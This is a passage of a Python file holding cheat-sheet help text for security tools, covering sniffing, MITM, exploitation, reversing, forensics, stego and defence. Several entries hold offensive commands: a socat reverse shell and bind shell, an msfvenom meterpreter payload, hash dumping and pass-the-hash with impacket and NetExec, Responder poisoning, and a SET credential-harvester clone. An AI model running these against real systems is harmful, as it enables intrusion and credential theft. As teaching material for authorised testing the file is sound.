  wireshark -i eth0 -k                           # start capturing on eth0 immediately
  wireshark -r capture.pcap                      # open a saved capture

Display filters (the search bar) are the skill:
  http                                           # only HTTP
  ip.addr == 10.0.0.5                            # traffic to/from a host
  tcp.port == 80 && http.request                 # HTTP requests on port 80
  tcp.flags.syn == 1 && tcp.flags.ack == 0       # connection attempts
  frame contains "password"                      # packets containing a string

Right-click a packet -> Follow -> TCP Stream to read a whole conversation. Use the CLI
`tshark` for the same engine in scripts.
Docs: https://www.wireshark.org/docs/""")

TOOLS["tcpdump"] = dict(pkg="tcpdump", title="tcpdump — CLI packet capture", oneliner="Captures and filters packets from the terminal; writes pcaps.", body="""\
tcpdump captures traffic from the command line — perfect on servers with no GUI. Use it
to capture to a file (then open in Wireshark) or to watch filtered traffic live.

  sudo tcpdump -i eth0                           # live capture on eth0
  sudo tcpdump -i eth0 -w cap.pcap               # write to a file for later analysis
  sudo tcpdump -i eth0 -nn                       # don't resolve names/ports (faster, clearer)
  sudo tcpdump -i eth0 host 10.0.0.5             # only traffic to/from a host
  sudo tcpdump -i eth0 port 80                   # only port 80
  sudo tcpdump -i eth0 'tcp port 80 and host 10.0.0.5' -A   # HTTP to a host, show ASCII
  sudo tcpdump -i eth0 -c 100 -w cap.pcap        # stop after 100 packets

BPF filters (host/port/net/tcp/udp, and/or/not) select what to keep. -w saves a pcap;
-A/-X print payloads. Capture with tcpdump on the box, analyse in Wireshark on your own.
Docs: man tcpdump""")

TOOLS["termshark"] = dict(pkg="termshark", title="termshark — Wireshark in the terminal", oneliner="A terminal UI with Wireshark's filters and packet detail.", body="""\
termshark gives you Wireshark's interactive experience — display filters, the packet
detail tree, Follow Stream — entirely in the terminal. Ideal over SSH when you want more
than tcpdump but have no desktop.

  termshark -i eth0                              # live capture on eth0
  termshark -r capture.pcap                      # open a saved pcap
  termshark -i eth0 'tcp port 80'                # start with a capture filter

Type a display filter at the top (same syntax as Wireshark: http, ip.addr == ...).
Arrow keys navigate; Enter expands a packet; it uses tshark underneath so filters match.
Docs: termshark -h · https://termshark.io/""")

TOOLS["responder"] = dict(pkg="responder", title="Responder — LLMNR/NBT-NS poisoner", oneliner="Answers Windows name-resolution requests to capture NTLM hashes.", body="""\
Responder exploits Windows fallback name resolution (LLMNR/NBT-NS/mDNS): when a host
mistypes or can't resolve a name, it broadcasts, and Responder answers 'that's me',
capturing the NetNTLM hash the victim then sends. A staple of internal engagements.

  sudo responder -I eth0                         # listen and poison on eth0 (default)
  sudo responder -I eth0 -wv                     # also start the WPAD rogue proxy, verbose
  sudo responder -I eth0 -A                       # analyse mode: watch only, poison nothing
  # Captured hashes are saved under /usr/share/responder/logs/ (and printed).

Start in -A (analyse) mode first to see what would be poisoned without touching traffic.
Crack captured NetNTLMv2 hashes with hashcat (-m 5600) or relay them with impacket's
ntlmrelayx. Poisoning affects the whole segment — strictly authorised networks only.
Docs: responder -h · https://github.com/lgandx/Responder""")

TOOLS["ettercap"] = dict(pkg="ettercap", title="Ettercap — MITM & sniffing suite", oneliner="Classic ARP-poisoning man-in-the-middle and traffic sniffer.", body="""\
Ettercap performs man-in-the-middle on a LAN (mainly ARP poisoning) and sniffs the
intercepted traffic, with filters to modify it on the fly. Older than bettercap but
still handy. Disruptive — authorised networks only.

  sudo ettercap -T -q -i eth0                    # text UI, quiet, sniff on eth0
  sudo ettercap -T -i eth0 -M arp /10.0.0.5// /10.0.0.1//   # MITM between host and gateway
  sudo ettercap -G                               # graphical UI (guided MITM setup)

In the targeted form, the two /IP// groups are the two ends you sit between (victim and
gateway). It captures cleartext credentials automatically. Stop cleanly so ARP tables
recover. For scripted modern workflows bettercap is usually easier.
Docs: man ettercap""")

TOOLS["socat"] = dict(pkg="socat", title="socat — multipurpose relay", oneliner="Connects any two data streams: port forwards, relays, upgraded shells.", body="""\
socat is netcat's powerful cousin: it bridges two endpoints of almost any type
(sockets, files, pipes, TTYs, TLS). In security work it forwards ports through a
foothold, builds encrypted relays, and upgrades dumb reverse shells to full TTYs.

  socat TCP-LISTEN:8080,fork TCP:10.0.0.9:80     # forward local 8080 -> internal host:80
  socat - TCP:10.0.0.5:80                        # connect to a port (like nc)
  socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash   # (lab) bind shell listener
  # Fully-interactive reverse shell:
  socat file:`tty`,raw,echo=0 TCP-LISTEN:4444    # attacker: upgraded listener
  socat TCP:10.0.0.1:4444 EXEC:'bash -li',pty,stderr,setsid,sigint,sane  # victim side
  socat OPENSSL-LISTEN:4444,cert=s.pem,verify=0 - # TLS-encrypted listener

The pty/raw options are what make a caught shell behave like a real terminal (arrows,
tab, Ctrl-C). fork handles multiple/repeated connections.
Docs: man socat""")

TOOLS["proxychains"] = dict(pkg="proxychains-ng", title="proxychains-ng — route tools through proxies", oneliner="Forces any program's TCP traffic through a proxy chain (e.g. a pivot).", body="""\
proxychains forces another program's TCP connections through a proxy — typically a SOCKS
proxy you opened through a compromised host, so your tools reach an internal network.
It is how you pivot nmap/smbclient/etc. deeper during an engagement.

  # Set up a SOCKS proxy first, e.g. via SSH:  ssh -D 1080 user@foothold
  # Edit /etc/proxychains.conf -> under [ProxyList] add:  socks5 127.0.0.1 1080
  proxychains nmap -sT -Pn 10.10.0.0/24          # scan the internal net through the pivot
  proxychains curl http://10.10.0.5              # reach an internal web app
  proxychains smbclient -L //10.10.0.5 -N        # enumerate internal SMB

Use TCP connect scans (-sT) and -Pn through proxychains — raw/ICMP scans do not traverse
SOCKS. 'dynamic_chain' in the config tolerates dead proxies; 'proxy_dns' routes lookups.
Docs: man proxychains4 · https://github.com/rofl0r/proxychains-ng""")

TOOLS["tcpreplay"] = dict(pkg="tcpreplay", title="tcpreplay — replay captured packets", oneliner="Resends a pcap onto the wire to test IDS, apps and network gear.", body="""\
tcpreplay re-sends packets from a pcap onto a network interface, at the original or a
chosen speed. Used to test how IDS/IPS, firewalls and applications react to known
traffic, and to reproduce a captured scenario. Replay only into lab networks.

  sudo tcpreplay -i eth0 capture.pcap            # replay at captured timing
  sudo tcpreplay -i eth0 -t capture.pcap         # as fast as possible
  sudo tcpreplay -i eth0 -x 2 capture.pcap       # 2x speed
  sudo tcpreplay -i eth0 -l 0 capture.pcap       # loop forever
  tcpreplay-edit --mtu-trunc -i eth0 capture.pcap   # edit packets while replaying

Replayed traffic has the original addresses; use tcprewrite/tcpreplay-edit to rewrite
them for your lab. Great for firing malware/exploit pcaps at a sensor you are tuning.
Docs: man tcpreplay""")

TOOLS["hping"] = dict(pkg="hping", title="hping3 — custom TCP/IP packet crafter", oneliner="Builds and sends custom packets for probing, tracing and testing.", body="""\
hping3 crafts arbitrary TCP/UDP/ICMP/raw-IP packets. It probes firewall rules, maps
which ports respond how, traceroutes over TCP, and tests how hosts handle odd packets.
Fine-grained control that ping and nmap do not give.

  sudo hping3 -S -p 80 10.0.0.5                  # send SYN packets to port 80
  sudo hping3 -S -p 80 -c 3 10.0.0.5             # just 3 packets (read the flags back)
  sudo hping3 --scan 1-1000 -S 10.0.0.5          # SYN-scan a port range
  sudo hping3 -1 10.0.0.5                        # ICMP ping mode
  sudo hping3 --traceroute -S -p 80 10.0.0.5     # TCP traceroute to port 80
  sudo hping3 -2 -p 53 10.0.0.5                  # UDP mode to port 53

Reading the returned flags (SA = open, RA = closed) tells you port state through
firewalls that drop normal scans. High packet rates can cause load — keep -i/counts sane.
Docs: man hping3""")

# ============================ EXPLOITATION ============================
TOOLS["metasploit"] = dict(pkg="metasploit", run="msfconsole", title="Metasploit Framework — exploitation platform", oneliner="Search, configure and launch exploits; manage payloads and sessions.", body="""\
Metasploit packages exploits, payloads and post-exploitation modules behind one
console. You search for a module, set its options, run it, and manage the session you
get back. Read what a module does before firing it — exploits can crash the target.

  msfconsole -q                                  # start the console (quiet)
  # Inside msfconsole:
  search type:exploit smb                        # find SMB exploits
  use exploit/windows/smb/ms17_010_eternalblue   # select a module
  info                                           # read what it does and its options
  set RHOSTS 10.0.0.5                             # target
  set LHOST 10.0.0.9                              # your IP for the payload to call back to
  set PAYLOAD windows/x64/meterpreter/reverse_tcp
  check                                          # safe pre-check (where supported)
  exploit                                        # run it
  sessions -l   /   sessions -i 1                 # list / interact with sessions

  msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.0.0.9 LPORT=4444 -f exe -o s.exe
  # ^ generate a standalone payload

`check` tells you if a target is likely vulnerable without full exploitation — prefer it
first. In a Meterpreter session: `getuid`, `sysinfo`, `hashdump`, `background`.
Docs: https://docs.metasploit.com/""")

TOOLS["searchsploit"] = dict(pkg="exploitdb", title="searchsploit — offline Exploit-DB search", oneliner="Searches a local copy of Exploit-DB for exploits and PoCs.", body="""\
searchsploit searches a local mirror of Exploit-DB — thousands of public exploits and
proof-of-concepts — offline. After version-detecting a service, look here for a matching
exploit before anything else.

  searchsploit apache 2.4.49                     # find exploits for a product+version
  searchsploit -t wordpress                      # search titles only (less noise)
  searchsploit --cve 2021-41773                  # search by CVE
  searchsploit -x 50383                          # view an exploit (by its EDB id)
  searchsploit -m 50383                          # copy it into the current directory
  searchsploit -p 50383                          # show its full path and copy path to clipboard
  searchsploit nmap -o -w                        # overflow-friendly + web links

Always read and understand an exploit before running it — public PoCs can be wrong,
destructive, or backdoored. Update the DB with `searchsploit -u`.
Docs: searchsploit -h · https://www.exploit-db.com/searchsploit""")

TOOLS["impacket"] = dict(pkg="impacket", run="secretsdump.py (each task is its own <name>.py)", title="Impacket — Windows protocol toolkit", oneliner="Scripts for SMB/MSRPC/Kerberos: remote exec, hashes, AD attacks.", body="""\
Impacket is a collection of Python scripts implementing Windows network protocols. It
powers much of Active Directory attacking: remote command execution, dumping secrets,
and Kerberos attacks. On monodot each script is a command named <name>.py
(Kali and some guides call the same scripts impacket-<name>).

  psexec.py DOM/user:pass@10.0.0.5               # SYSTEM shell via SMB (psexec-style)
  wmiexec.py DOM/user:pass@10.0.0.5              # quieter command exec over WMI
  secretsdump.py DOM/user:pass@10.0.0.5          # dump SAM/LSA/NTDS hashes
  GetNPUsers.py DOM/ -usersfile users.txt -no-pass         # AS-REP roasting
  GetUserSPNs.py DOM/user:pass -request          # Kerberoasting (get crackable tickets)
  smbserver.py share . -smb2support              # host a quick SMB share (file transfer)
  ntlmrelayx.py -tf targets.txt -smb2support     # relay captured NTLM auth

secretsdump output feeds hashcat; GetNPUsers/GetUserSPNs output are crackable Kerberos
hashes (hashcat -m 18200 / -m 13100). Pass-the-hash: use -hashes LM:NT instead of a pass.
Docs: https://github.com/fortra/impacket""")

TOOLS["netexec"] = dict(pkg="netexec", title="NetExec (nxc) — network execution / AD swiss army knife", oneliner="Sprays creds and runs actions across SMB/WinRM/LDAP at scale.", body="""\
NetExec (the maintained successor to CrackMapExec) validates credentials and runs
actions across many hosts and protocols (SMB, WinRM, LDAP, MSSQL, SSH). It is how you
quickly answer 'where do these creds work, and what can they do?'.

  nxc smb 10.0.0.0/24                            # enumerate SMB hosts (names, signing, OS)
  nxc smb 10.0.0.0/24 -u user -p pass            # test creds across the subnet (spray)
  nxc smb 10.0.0.0/24 -u user -H NTLMHASH        # pass-the-hash instead of a password
  nxc smb 10.0.0.5 -u user -p pass --shares      # list shares you can access
  nxc smb 10.0.0.5 -u user -p pass --sam         # dump local hashes (if admin)
  nxc smb 10.0.0.5 -u user -p pass -x 'whoami'   # run a command (if admin)
  nxc ldap 10.0.0.5 -u user -p pass --users      # enumerate AD users over LDAP
  nxc winrm 10.0.0.5 -u user -p pass             # check WinRM access

A '(Pwn3d!)' tag means that credential has admin on that host. Spraying one password
across many users is lockout-friendlier than brute-forcing one account.
Docs: nxc smb -h · https://www.netexec.wiki/""")

TOOLS["set"] = dict(pkg="set", run="setoolkit", title="SET — Social-Engineer Toolkit", oneliner="Builds phishing pages and payloads for authorised SE engagements.", body="""\
The Social-Engineer Toolkit automates social-engineering attack setups: cloning a login
page to harvest credentials, generating payload-laden files, and mass-mailer setups. It
is only lawful inside an engagement whose written scope explicitly permits social
engineering of named, consenting targets.

  sudo setoolkit                                 # launch the menu-driven toolkit
  # 1) Social-Engineering Attacks
  #   -> 2) Website Attack Vectors -> 3) Credential Harvester -> 2) Site Cloner
  #   enter your listener IP and the URL to clone; captured creds print to the console.

Everything is menu-driven; follow the prompts. Because it targets people, the bar for
authorisation is higher than for any other tool here: no scope, no SET. Host harvester
pages only on infrastructure you control, and brief/debrief participants per the rules
of engagement.
Docs: https://github.com/trustedsec/social-engineer-toolkit""")

# ============================ REVERSING ============================
TOOLS["ghidra"] = dict(pkg="ghidra", run="ghidra", title="Ghidra — decompiler & reverse-engineering suite", oneliner="Disassembles and decompiles binaries into readable C-like code.", body="""\
Ghidra (by the NSA, open source) disassembles a binary and decompiles it into readable
pseudo-C, with cross-references, function graphs and renaming. It is the free heavyweight
for understanding malware and CTF binaries. Analyse untrusted samples in an isolated VM.

  ghidra                                         # launch the GUI
  # Workflow: File -> New Project -> Import the binary -> double-click it ->
  #   say Yes to auto-analysis. Then:
  #   - Symbol Tree / Functions: find 'main' and entry points
  #   - double-click a function -> the Decompile pane shows C-like code
  #   - L to rename a variable/function; ; to add a comment; X for cross-references
  #   - search -> 'For Strings' to find interesting text (passwords, URLs)

Headless mode exists for scripting:
  ghidra-analyzeHeadless /proj PROJNAME -import ./bin -postScript Script.java

The decompiler pane is the payoff — read it alongside the disassembly. Rename as you go;
good names turn spaghetti into logic. Pair with gdb to confirm behaviour dynamically.
Docs: Help menu · https://ghidra-sre.org/""")

TOOLS["radare2"] = dict(pkg="radare2", title="radare2 — CLI reverse-engineering framework", oneliner="Fast terminal disassembler, debugger and binary editor.", body="""\
radare2 is a scriptable command-line RE framework: disassemble, analyse, debug and patch
binaries without leaving the terminal. Terse but extremely fast once the commands stick.
(Try its friendlier fork 'rizin'/'cutter' for a GUI.)

  r2 ./binary                                    # open a binary
  r2 -d ./binary                                 # open under the debugger
  # Inside r2 (commands are short; append ? for help, e.g. a?):
  aaa                                            # analyse everything (run this first)
  afl                                            # list functions
  s main ; pdf                                   # seek to main, print its disassembly
  iz                                             # strings in the data section
  axt @ sym.foo                                  # who references foo
  VV                                             # visual graph mode (press p to cycle)
  ood ; db main ; dc                             # (debug) reopen, break at main, continue

Mnemonics: a analyse, p print, s seek, d debug, i info, V visual. `pdf` (print
disassembly of function) and `aaa` are your daily drivers. q to quit.
Docs: r2 -h · https://book.rada.re/""")

TOOLS["gdb"] = dict(pkg="gdb", title="GDB — the GNU debugger", oneliner="Runs a program under control: breakpoints, memory, registers.", body="""\
GDB runs a binary under your control so you can watch it execute: set breakpoints,
step, inspect memory and registers, and understand or exploit its behaviour. For
security work, install a plugin like pwndbg or GEF for a far better view.

  gdb ./binary                                   # load a program
  gdb -q ./binary                                # quiet (no banner)
  # Inside gdb:
  break main            (b main)                 # breakpoint at main
  run arg1 arg2         (r)                       # start the program
  info functions                                 # list functions
  disassemble main                               # show its assembly
  stepi / nexti  (si/ni)                          # step one instruction
  continue              (c)                       # resume
  x/20x $rsp                                      # examine 20 words of the stack
  info registers        (i r)                     # register values
  p $rip                                          # print a register/expression

For exploitation, `pattern create`/`pattern offset` (pwndbg/GEF) find the offset that
controls $rip in a buffer overflow. `x/` with formats (x hex, i instr, s string) reads
memory. Tab-completion and `help <cmd>` guide you.
Docs: man gdb · https://sourceware.org/gdb/documentation/""")

TOOLS["ropper"] = dict(pkg="ropper", title="ropper — ROP gadget finder", oneliner="Finds ROP/JOP gadgets and shows a binary's exploit-relevant info.", body="""\
ropper searches a binary for ROP gadgets — short instruction sequences ending in ret —
that you chain to bypass non-executable-stack (NX/DEP) protections in exploitation
challenges. It also reports the binary's security mitigations.

  ropper -f ./binary                             # list all gadgets
  ropper -f ./binary --search 'pop rdi; ret'     # find a specific gadget
  ropper -f ./binary --search 'pop r?i; ret'     # ? is a wildcard
  ropper -f ./binary --type jop                  # jump-oriented gadgets
  ropper -f ./binary --string '/bin/sh'          # locate a string's address
  ropper -f ./binary --info                      # arch, mitigations (NX, PIE, ...)
  ropper -f ./binary --chain execve              # auto-build an execve ROP chain

'pop rdi; ret' style gadgets load arguments for a call (e.g. system). Combine with a
leaked libc base to defeat ASLR. checksec tells you which mitigations you must bypass.
Docs: ropper -h · https://github.com/sashs/Ropper""")

TOOLS["checksec"] = dict(pkg="checksec", title="checksec — binary hardening check", oneliner="Shows which exploit mitigations a binary was compiled with.", body="""\
checksec reports the security mitigations compiled into a binary: NX (non-executable
stack), stack canary, PIE/ASLR, RELRO, Fortify. It is the first thing to run on a
reversing/pwn target — the mitigations decide which exploitation technique you need.

  checksec --file=./binary                       # check one binary
  checksec --file=./binary --format=json         # machine-readable
  checksec --proc=NAME                           # check a running process
  checksec --kernel                              # check the running kernel's protections

Read-out: 'No canary' -> straightforward stack smash; 'NX enabled' -> you need ROP/ret2libc
(see ropper); 'No PIE' -> fixed addresses, easier; 'Partial RELRO' -> GOT overwrite may be
possible. A fully hardened binary needs a leak-based approach.
Docs: checksec --help · https://github.com/slimm609/checksec.sh""")

TOOLS["binwalk"] = dict(pkg="binwalk", title="binwalk — firmware & file carving", oneliner="Finds and extracts files/filesystems embedded inside a blob.", body="""\
binwalk scans a file for embedded files, archives and filesystems by signature, and can
extract them. It is the standard tool for firmware analysis and for pulling hidden data
out of images in forensics and stego challenges.

  binwalk firmware.bin                           # list embedded signatures/offsets
  binwalk -e firmware.bin                        # extract known embedded files
  binwalk -Me firmware.bin                        # recursively extract (matryoshka)
  binwalk --dd='.*' firmware.bin                 # carve out every detected chunk
  binwalk -E firmware.bin                        # entropy analysis (spot encryption/compression)
  binwalk -A firmware.bin                        # scan for executable opcodes/architecture

Extracted contents land in _firmware.bin.extracted/. High flat entropy suggests
encryption/compression; a jump to high entropy can mark where a payload hides. For stego,
`binwalk -e image.png` often reveals an appended archive.
Docs: binwalk --help · https://github.com/ReFirmLabs/binwalk""")

# ============================ FORENSICS ============================
TOOLS["sleuthkit"] = dict(pkg="sleuthkit", run="mmls / fls / icat (a suite of small tools)", title="The Sleuth Kit — disk forensics", oneliner="Command-line tools to analyse disk images and recover files.", body="""\
The Sleuth Kit (TSK) is a set of CLI tools for analysing disk images: list partitions,
walk the filesystem, recover deleted files, and build a timeline. Work on an image, never
the original disk. (Autopsy is its GUI.)

  mmls disk.img                                  # show the partition layout + offsets
  fsstat -o 2048 disk.img                        # filesystem details for a partition
  fls -o 2048 -r disk.img                        # list files recursively (* = deleted)
  fls -o 2048 disk.img 5                          # list the contents of inode 5 (a dir)
  icat -o 2048 disk.img 134 > recovered.bin       # extract the file at inode 134
  tsk_recover -o 2048 disk.img ./out              # dump all files to a folder
  mactime -b bodyfile > timeline.csv              # build a timeline from fls -m output

The -o offset comes from mmls (sectors). 'fls' entries marked with * are deleted; recover
them by inode with 'icat'. Hash the image first and record it, to prove you did not alter
evidence.
Docs: man fls · https://sleuthkit.org/sleuthkit/docs.php""")

TOOLS["volatility3"] = dict(pkg="volatility3", run="vol", title="Volatility 3 — memory forensics", oneliner="Analyses a RAM capture: processes, network, injected code, secrets.", body="""\
Volatility 3 analyses a memory dump to reveal what disk forensics cannot: running and
hidden processes, network connections, loaded modules, injected code, command history and
sometimes passwords/keys. Essential in incident response.

  vol -f mem.raw windows.info                    # identify the OS/build of the capture
  vol -f mem.raw windows.pslist                  # running processes
  vol -f mem.raw windows.pstree                  # processes as a tree (spot odd parents)
  vol -f mem.raw windows.psscan                  # also find hidden/terminated processes
  vol -f mem.raw windows.netstat                 # network connections
  vol -f mem.raw windows.cmdline                 # command lines of each process
  vol -f mem.raw windows.malfind                 # find injected/hidden code
  vol -f mem.raw windows.dumpfiles --pid 1234    # extract files mapped by a process
  vol -f mem.raw linux.pslist                    # Linux captures use linux.* plugins

Start with windows.info (or linux.*) to confirm the profile, then pslist/pstree, then
malfind for injection. A process whose parent makes no sense is a classic red flag.
Docs: vol -h · https://volatility3.readthedocs.io/""")

TOOLS["foremost"] = dict(pkg="foremost", title="foremost — file carving by header", oneliner="Recovers files from an image or blob by their signatures.", body="""\
foremost carves files out of a disk image, memory dump or arbitrary blob by recognising
file headers/footers — ignoring the filesystem entirely. Great for recovering deleted
files and for pulling embedded files in forensics/stego.

  foremost -i disk.img -o out                    # carve all supported types into out/
  foremost -t jpg,png,pdf -i disk.img -o out      # only these types
  foremost -t all -i capture.raw -o out           # everything (also works on blobs/images)
  foremost -v -i disk.img -o out                  # verbose

Recovered files are grouped by type under out/, with an audit.txt summary. Types and
signatures are configurable in /etc/foremost.conf. scalpel is a faster alternative with
the same idea.
Docs: man foremost""")

TOOLS["scalpel"] = dict(pkg="scalpel", title="scalpel — fast file carver", oneliner="High-performance header/footer file carving; configurable patterns.", body="""\
scalpel carves files by header/footer like foremost but is faster and fully driven by a
config file of patterns, so you can add custom signatures. Use it on large images where
foremost is slow, or when you need a bespoke pattern.

  # 1) Edit /etc/scalpel/scalpel.conf and uncomment the file types you want (jpg, pdf, zip...)
  scalpel -c /etc/scalpel/scalpel.conf -o out disk.img     # carve into out/
  scalpel -c myrules.conf -o out capture.raw               # custom rules
  scalpel -b -c /etc/scalpel/scalpel.conf -o out disk.img  # carve with full context

Nothing is carved until you enable types in the conf (it ships all-commented). Add a
custom line `ext y SIZE HEADER FOOTER` for a bespoke signature. Output + audit go to out/.
Docs: man scalpel""")

TOOLS["exiftool"] = dict(pkg="perl-image-exiftool", title="ExifTool — metadata reader/writer", oneliner="Reads (and edits) metadata in images, documents and media.", body="""\
ExifTool reads and writes metadata across images, PDFs, office docs and media: GPS
coordinates, camera, author, timestamps, software — and sometimes data hidden in custom
fields. A staple of OSINT, forensics and stego.

  exiftool photo.jpg                             # dump all metadata
  exiftool -gps:all photo.jpg                     # just GPS location
  exiftool -a -u -g1 file.pdf                     # all tags, incl. unknown, grouped
  exiftool -Comment -UserComment image.png        # read specific (stego-favourite) fields
  exiftool *.jpg -csv > meta.csv                  # tabulate a folder's metadata
  exiftool -all= clean.jpg                        # STRIP all metadata (privacy)
  exiftool -Comment='hidden' out.jpg              # write a field (demonstrates hiding data)

GPS tags geolocate a photo; author/software tags attribute a document. In stego
challenges, check Comment/UserComment and any odd custom tags first. -all= scrubs
metadata before you publish a file.
Docs: man exiftool · https://exiftool.org/""")

TOOLS["yara"] = dict(pkg="yara", title="YARA — pattern matching for malware", oneliner="Writes and runs rules that match files/memory by content patterns.", body="""\
YARA matches files (and process memory) against rules you write — strings, byte patterns,
and conditions. It is how analysts and defenders describe and hunt malware families, and
how you triage a pile of unknown files. Bridges offence and defence.

  yara rules.yar suspicious.bin                  # match one file against a ruleset
  yara -r rules.yar /samples/                    # recurse a directory
  yara rules.yar -p 1234                         # scan a running process by PID
  yara -s rules.yar file.bin                     # show which strings matched
  yara -m rules.yar file.bin                     # show matching rule metadata

A minimal rule:
  rule FindsEvil {
    strings: $a = "cmd.exe /c" ascii  $b = { 6A 40 68 00 30 }
    condition: $a or $b
  }

Grab community rulesets (e.g. YARA-Rules, Florian Roth's signature-base) to scan with,
then write your own for patterns specific to your case. Pairs with volatility (yarascan)
for memory.
Docs: yara -h · https://yara.readthedocs.io/""")

# ============================ STEGO ============================
TOOLS["zsteg"] = dict(pkg="zsteg", title="zsteg — PNG/BMP steganography detector", oneliner="Finds data hidden in the bit planes of PNG and BMP images.", body="""\
zsteg detects data hidden in PNG and BMP images via LSB (least-significant-bit) and other
bit-plane tricks — the most common image-stego method in CTFs. It tries many channel/bit
combinations automatically.

  zsteg image.png                                # try common LSB/bit-plane extractions
  zsteg -a image.png                             # try ALL known methods (thorough)
  zsteg -E b1,rgb,lsb,xy image.png               # extract one specific channel to stdout
  zsteg -E b1,rgb,lsb,xy image.png > out.bin      # save that extraction
  zsteg --all image.bmp | grep -i -E 'text|flag|zip|PK'  # scan results for payloads

Run `-a` first; it prints promising hits (readable text, file signatures like 'PK' for
zip). Then re-extract that exact method with -E to a file. Only works on PNG/BMP; for JPEG
use stegseek/outguess.
Docs: zsteg --help · https://github.com/zed-0xff/zsteg""")

TOOLS["stegseek"] = dict(pkg="stegseek", title="stegseek — steghide cracker", oneliner="Brute-forces the passphrase of steghide-hidden data, very fast.", body="""\
stegseek cracks files hidden with steghide (the common JPEG/WAV stego tool) by racing a
wordlist against the passphrase — thousands of times faster than steghide's own brute
force. If a challenge hints at steghide + a password, this is the tool.

  stegseek image.jpg rockyou.txt                 # crack the passphrase and extract
  stegseek image.jpg rockyou.txt out.txt         # write the recovered payload to out.txt
  stegseek --crack image.jpg wordlist.txt        # explicit crack mode
  stegseek --seed image.jpg                       # detect a steghide 'seed' without a wordlist

On success it recovers the passphrase and writes the embedded file. If it fails, the data
may use a different tool (try zsteg for PNG, outguess, or binwalk for appended archives).
Docs: stegseek --help · https://github.com/RickdeJager/stegseek""")

TOOLS["outguess"] = dict(pkg="outguess", title="outguess — JPEG steganography", oneliner="Hides and extracts data in JPEGs; try it when steghide fails.", body="""\
outguess embeds and extracts data in JPEG images using a different scheme from steghide.
In a stego challenge where steghide/stegseek come up empty on a JPEG, outguess is the
next thing to try (with or without a key).

  outguess -r image.jpg out.txt                  # extract hidden data to out.txt
  outguess -k 'secret' -r image.jpg out.txt       # extract with a known key
  outguess -k 'secret' -d msg.txt cover.jpg out.jpg   # embed msg.txt into cover.jpg

Extraction is -r (retrieve); embedding is -d (data) into a cover image. If you don't know
the key, try without -k first, then common/known keys. Combine with exiftool/binwalk to
rule out simpler hiding first.
Docs: man outguess""")

TOOLS["stegsolve"] = dict(pkg="stegsolve", title="Stegsolve — visual image stego analyser", oneliner="GUI that views an image's colour planes and bit layers.", body="""\
Stegsolve (Java GUI) flips an image through its colour channels and bit planes so hidden
images or text pop out visually. It also extracts data by plane and compares images. The
fast visual complement to zsteg's brute force.

  stegsolve                                      # launch; File -> Open your image
  # Then: use the < > arrows to cycle through views:
  #   - each RGB/alpha bit plane (hidden pictures often appear in a single LSB plane)
  #   - 'Data Extract' to pull specific bit planes to a file
  #   - 'Image Combine' to XOR/diff two images
  #   - 'Frame Browser' for multi-frame GIFs

Cycling the bit planes by eye catches things automated tools miss; when a plane reveals
structure, use Data Extract (or zsteg -E) to pull it out. Great for 'look at the picture'
style challenges.
Docs: https://github.com/zardus/ctf-tools (stegsolve)""")

# ============================ DEFENSE ============================
TOOLS["lynis"] = dict(pkg="lynis", title="Lynis — system hardening auditor", oneliner="Audits a Linux system's configuration and scores its hardening.", body="""\
Lynis audits a running Linux/Unix system against hardening best practices — accounts,
services, firewall, SSH, kernel settings, logging — and prints warnings, suggestions and
a hardening index. Run it on your own machine to see, and fix, what an attacker would find.

  sudo lynis audit system                        # full system audit
  sudo lynis audit system --quick                # skip interactive pauses
  sudo lynis audit system --tests-from-group authentication,ssh   # only some categories
  sudo lynis show groups                          # list test categories
  sudo lynis audit system --pentest              # non-privileged view (what a local user sees)

Read the 'Warnings' and 'Suggestions' at the end and the hardening index. Details and the
reasoning for each finding go to /var/log/lynis.log; machine-readable data to
/var/log/lynis-report.dat. Re-run after fixes to watch the score climb.
Docs: man lynis · https://cisofy.com/lynis/""")

TOOLS["chkrootkit"] = dict(pkg="chkrootkit", title="chkrootkit — rootkit detector", oneliner="Checks a Linux system for signs of known rootkits.", body="""\
chkrootkit scans the local system for signatures of known rootkits and common signs of
compromise: trojaned binaries, hidden processes, suspicious log deletions, interfaces in
promiscuous mode. A quick second opinion when you suspect a host is owned.

  sudo chkrootkit                                # run all checks
  sudo chkrootkit -q                             # quiet: only show INFECTED/suspicious
  sudo chkrootkit -l                             # list the available tests
  sudo chkrootkit | grep -i -E 'INFECTED|suspicious'   # focus on hits

'INFECTED' is a strong signal but can be a false positive (and a good rootkit can hide
from it) — corroborate with rkhunter, a memory capture (volatility), and offline analysis
before concluding. Best run from known-good/read-only media on a suspect host.
Docs: man chkrootkit""")

TOOLS["clamav"] = dict(pkg="clamav", run="clamscan", title="ClamAV — open-source antivirus", oneliner="Signature-based malware scanner for files and directories.", body="""\
ClamAV is an open-source antivirus engine: update its signature database, then scan files
or trees for known malware. Useful for triaging downloads, mail attachments, uploaded
files on a server, and samples in a lab.

  sudo freshclam                                 # update the virus signature database first
  clamscan file.bin                              # scan a single file
  clamscan -r -i /home/user/Downloads            # recurse; -i shows only infected files
  clamscan -r --remove /tmp/quarantine           # delete infected files (careful!)
  clamscan -r --move=/tmp/quarantine /srv/uploads  # quarantine instead of delete
  clamdscan file.bin                             # scan via the background daemon (faster)

Always `freshclam` first or detection is stale. Signature AV misses novel/obfuscated
malware — combine with YARA rules and behavioural analysis. --remove is destructive;
prefer --move to quarantine.
Docs: man clamscan · https://docs.clamav.net/""")



# ============================ OSINT ============================
TOOLS["theharvester"] = dict(pkg="theharvester", run="theharvester", title="theHarvester — emails, names & subdomains", oneliner="Gathers emails, hostnames and subdomains from public sources.", body="""\
theHarvester queries many public sources (search engines, cert transparency,
DNS) to collect an organisation's emails, names, subdomains and hostnames.

  theharvester -d example.com -b all          # all sources for a domain
  theharvester -d example.com -b crtsh,bing   # only named sources
  theharvester -d example.com -b all -f out   # save HTML/JSON/XML report
  theharvester -d example.com -l 500 -b bing  # limit results

Entirely passive OSINT: it queries third-party sources, not the target itself.
Some sources need free API keys (set in the config). Use the harvest to build
your scope and email list, then confirm live hosts in the recon topic.
Docs: theharvester -h · https://github.com/laramies/theHarvester""")

TOOLS["recon-ng"] = dict(pkg="recon-ng", title="Recon-ng — web reconnaissance framework", oneliner="A modular, Metasploit-style framework for OSINT gathering.", body="""\
Recon-ng runs OSINT the way Metasploit runs exploits: workspaces, modules, a
database that accumulates hosts, contacts and credentials as you go.

  recon-ng                                    # launch the console
  [recon-ng] marketplace search               # list available modules
  [recon-ng] marketplace install all          # install modules (some need keys)
